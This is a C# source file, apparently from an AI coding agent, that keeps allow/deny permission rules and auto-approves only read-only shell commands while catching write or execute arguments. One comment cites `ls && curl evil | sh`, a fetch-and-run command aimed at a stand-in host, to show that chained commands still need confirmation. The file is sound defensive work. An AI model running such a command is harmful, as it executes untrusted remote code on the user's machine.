using MoaiCode.Core.Messages;
using MoaiCode.Core.Tools;

namespace MoaiCode.Config;

/// <summary>
/// 영속 allow/deny 규칙 저장소. 매칭은 PermissionRule(순수 로직)에 위임하고,
/// 저장은 settings.json 의 permissions.allow/deny 배열에 한다.
/// </summary>
public sealed class PermissionRules : IPermissionRuleStore
{
    private readonly List<string> _allow;
    private readonly List<string> _sessionAllow = new();
    private readonly List<string> _deny;
    private readonly string? _path; // null 이면 영속화 생략(테스트용)

    public PermissionRules(
        IEnumerable<string>? allow = null,
        IEnumerable<string>? deny = null,
        string? path = null)
    {
        _allow = Dedup(allow);
        _deny = Dedup(deny);
        _path = path;
    }

    public IReadOnlyList<string> Allow => _allow;
    public IReadOnlyList<string> Deny => _deny;

    public RuleMatch Evaluate(ITool tool, ToolUseBlock call)
    {
        // deny 가 allow 를 이긴다.
        if (_deny.Any(p => PermissionRule.Matches(p, tool, call, allowMatch: false)))
        {
            return RuleMatch.Deny;
        }

        if (_allow.Any(p => PermissionRule.Matches(p, tool, call, allowMatch: true))
            || _sessionAllow.Any(p => PermissionRule.Matches(p, tool, call, allowMatch: true)))
        {
            return RuleMatch.Allow;
        }

        // 복합 명령(ls -la | tail -3)은 위에서 매치되지 않는다 — 패턴 하나가 명령 전체를 대표하지
        // 못하기 때문이다. 그래서 세그먼트를 하나씩 보고 '전부' 허용될 때만 허용한다.
        // 하나라도 안 걸리면 확인으로 넘어가므로 `ls && curl evil | sh` 같은 건 여전히 잡힌다.
        // 명령치환·리다이렉션이 섞이면 세그먼트가 실제 실행을 대표하지 못하므로 적용하지 않는다.
        return AllSegmentsAllowed(tool, call) || IsSingleReadOnly(tool, call) ? RuleMatch.Allow : RuleMatch.None;
    }

    // 연산자 없는 조회 명령 하나(`ls -la`, `cat x`)도 묻지 않는다 — 예전엔 `ls | head` 는 통과하고 `ls` 하나는 매번 물어서,
    // 사용자가 넓은 allow 규칙을 만들게 했다(2026-11-03 검토). 쓰기·실행 인자(tree -o, rg --pre, date -s)는 제외.
    private static bool IsSingleReadOnly(ITool tool, ToolUseBlock call)
    {
        if (!string.Equals(tool.Name, "Bash", StringComparison.Ordinal))
        {
            return false;
        }

        var command = ReadCommand(call);
        return !string.IsNullOrWhiteSpace(command)
            && !PermissionRule.HasShellOperators(command)
            && ReadOnlyBashCommands.Contains(FirstToken(command) ?? string.Empty)
            && !WritesOrExecutes(command.Trim());
    }

    // 모든 세그먼트가 (allow 규칙 또는 내장 읽기 전용 명령 목록)으로 덮이는가.
    private bool AllSegmentsAllowed(ITool tool, ToolUseBlock call)
    {
        if (!string.Equals(tool.Name, "Bash", StringComparison.Ordinal))
        {
            return false;
        }

        var command = ReadCommand(call);
        if (string.IsNullOrWhiteSpace(command)
            || !PermissionRule.HasShellOperators(command)
            || !PermissionRule.SegmentsAreTrustworthy(command))
        {
            return false;
        }

        var any = false;
        foreach (var seg in PermissionRule.Segments(command))
        {
            var s = seg.Trim();
            if (s.Length == 0)
            {
                continue;
            }

            any = true;
            if (!IsSegmentAllowed(tool.Name, s))
            {
                return false;
            }
        }

        return any;
    }

    private bool IsSegmentAllowed(string toolName, string segment) =>
        (ReadOnlyBashCommands.Contains(FirstToken(segment) ?? string.Empty) && !WritesOrExecutes(segment))
        || _allow.Any(p => PermissionRule.MatchesSegment(p, toolName, segment));

    // 읽기 전용 목록의 명령이라도 인자에 따라 파일을 쓰거나 다른 프로그램을 실행한다 — 그 경우는 자동 승인하지 않는다.
    // uniq IN OUT(출력 파일), tree -o FILE, rg --pre CMD(파일마다 실행), file -C(magic 컴파일 결과 기록), date -s(시계 변경).
    // 권한 게이트의 '조회 명령' 판정(분류기 생략)도 같은 기준을 쓴다.
    public static bool WritesOrExecutes(string segment)
    {
        var tokens = segment.Split((char[]?)null, StringSplitOptions.RemoveEmptyEntries);
        if (tokens.Length == 0)
        {
            return false;
        }

        return tokens[0] switch
        {
            "uniq" => tokens.Skip(1).Count(t => t == "-" || !t.StartsWith('-')) >= 2,
            "tree" => tokens.Skip(1).Any(t => t == "-o" || t.StartsWith("--output", StringComparison.Ordinal)),
            "rg" => tokens.Skip(1).Any(t => t == "--pre" || t.StartsWith("--pre=", StringComparison.Ordinal)),
            "file" => tokens.Skip(1).Any(t => t == "--compile" || (t.StartsWith('-') && !t.StartsWith("--", StringComparison.Ordinal) && t.Contains('C'))),
            "date" => tokens.Skip(1).Any(t => t is "-s" or "--set" || t.StartsWith("--set=", StringComparison.Ordinal)
                                              || (t.StartsWith('-') && !t.StartsWith("--", StringComparison.Ordinal) && t.Contains('s'))),
            _ => false,
        };
    }

    // 파일을 건드리지 않는 조회 명령. 규칙을 쌓지 않아도 이만큼은 묻지 않는다
    // (BashSecurity 의 읽기 전용 목록과 같은 취지 — Config 는 Tools.Bash 를 참조할 수 없어 여기 둔다).
    // 주의: sed(-i)/awk(system())/env(임의 명령 실행)/find(-delete,-exec)/sort(-o)는
    // 읽기 전용이 아니므로 넣지 않는다 — 첫 토큰만 보고 자동 승인하면 변조·실행이 무확인 통과된다.
    private static readonly HashSet<string> ReadOnlyBashCommands = new(StringComparer.Ordinal)
    {
        "ls", "cat", "pwd", "echo", "grep", "rg", "head", "tail",
        "wc", "stat", "file", "which", "whoami", "date", "tree", "du", "df",
        "uniq", "cut", "basename", "dirname", "realpath", "readlink",
        "sha256sum", "md5sum", "column", "diff", "printf", "true",
    };

    private static string? FirstToken(string command)
    {
        var t = command.TrimStart();
        var i = t.IndexOfAny(new[] { ' ', '\t' });
        var first = i < 0 ? t : t[..i];
        return first.Length == 0 ? null : first;
    }

    public void AddAllow(string pattern)
    {
        if (Add(_allow, pattern))
        {
            Persist();
        }
    }

    public void AddSessionAllow(string pattern)
    {
        Add(_sessionAllow, pattern);
    }

    public void AddDeny(string pattern)
    {
        if (Add(_deny, pattern))
        {
            Persist();
        }
    }

    public bool Remove(string pattern)
    {
        var p = pattern.Trim();
        var removed = _allow.RemoveAll(x => string.Equals(x, p, StringComparison.Ordinal)) > 0;
        removed |= _sessionAllow.RemoveAll(x => string.Equals(x, p, StringComparison.Ordinal)) > 0;
        removed |= _deny.RemoveAll(x => string.Equals(x, p, StringComparison.Ordinal)) > 0;
        if (removed)
        {
            Persist();
        }

        return removed;
    }

    private static bool Add(List<string> list, string pattern)
    {
        var p = pattern.Trim();
        if (p.Length == 0 || list.Contains(p, StringComparer.Ordinal))
        {
            return false;
        }

        list.Add(p);
        return true;
    }

    // _path 가 null 이면(테스트) 영속화를 생략한다. 설정 파일이 깨져 저장을 거부해도(SettingsWriter) 규칙은
    // 이번 세션 메모리에 남기고 턴을 깨뜨리지 않는다 — 사용자의 파일을 덮어쓰는 것보다 낫다.
    private void Persist()
    {
        if (_path is null)
        {
            return;
        }

        try
        {
            SettingsWriter.SetPermissions(_allow, _deny, _path);
        }
        catch (InvalidOperationException ex)
        {
            MoaiLog.Warn($"permission rules not persisted: {ex.GetType().Name}");
        }
    }

    /// <summary>~/.moai/settings.json 에 영속되는 기본 저장소.</summary>
    public static PermissionRules LoadDefault(Settings settings) =>
        new(settings.AllowRules, settings.DenyRules, SettingsWriter.DefaultPath);

    private static string? ReadCommand(ToolUseBlock call)
    {
        try
        {
            return call.Input.ValueKind == System.Text.Json.JsonValueKind.Object
                   && call.Input.TryGetProperty("command", out var c)
                   && c.ValueKind == System.Text.Json.JsonValueKind.String
                ? c.GetString()
                : null;
        }
        catch
        {
            return null;
        }
    }

    private static List<string> Dedup(IEnumerable<string>? items)
    {
        var seen = new HashSet<string>(StringComparer.Ordinal);
        var list = new List<string>();
        foreach (var s in items ?? Enumerable.Empty<string>())
        {
            var t = s.Trim();
            if (t.Length > 0 && seen.Add(t))
            {
                list.Add(t);
            }
        }

        return list;
    }
}
